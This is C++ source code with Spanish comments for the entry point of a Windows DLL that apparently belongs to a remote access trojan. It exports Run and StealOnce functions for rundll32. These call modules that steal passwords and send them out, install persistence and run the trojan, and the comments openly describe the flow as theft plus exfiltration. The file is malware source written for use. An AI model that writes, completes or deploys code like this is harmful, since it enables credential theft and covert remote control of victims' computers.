// Punto de entrada DLL: rundll32 spark.dll,Run  |  rundll32 spark.dll,StealOnce
// No auto-arranca en DLL_PROCESS_ATTACH: el host decide llamando a Run/StealOnce.
#include <windows.h>
#include <gdiplus.h>
#include "modules/rat.h"
#include "modules/stealpass.h"

#pragma comment(lib, "gdiplus.lib")

static HMODULE gHmod = nullptr;
static HANDLE gWorker = nullptr;

static DWORD WINAPI DllWorker(LPVOID) {
    SetRatDllMode(gHmod);
    bool first = ClaimRatInstance();  // false = ya hay residente

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = RunStealPassAndExfil();

    if (!first) {
        if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
        return 0;  // single pass, el hilo muere y Run() retorna
    }
    InstallRatDllPersistence();
    RunRat(sys.user, sys.host);  // no retorna
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}

extern "C" __declspec(dllexport) void CALLBACK Run(HWND, HINSTANCE, LPSTR, int) {
    if (!gWorker)
        gWorker = CreateThread(nullptr, 0, DllWorker, nullptr, 0, nullptr);
    if (gWorker)
        WaitForSingleObject(gWorker, INFINITE);
}

// Una sola pasada de robo+exfil y retorna (no instala persistencia ni reside).
extern "C" __declspec(dllexport) void CALLBACK StealOnce(HWND, HINSTANCE, LPSTR, int) {
    SetRatDllMode(gHmod);
    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);
    RunStealPassAndExfil();
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
}

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        gHmod = (HMODULE)h;
        DisableThreadLibraryCalls((HMODULE)h);
    }
    return TRUE;
}
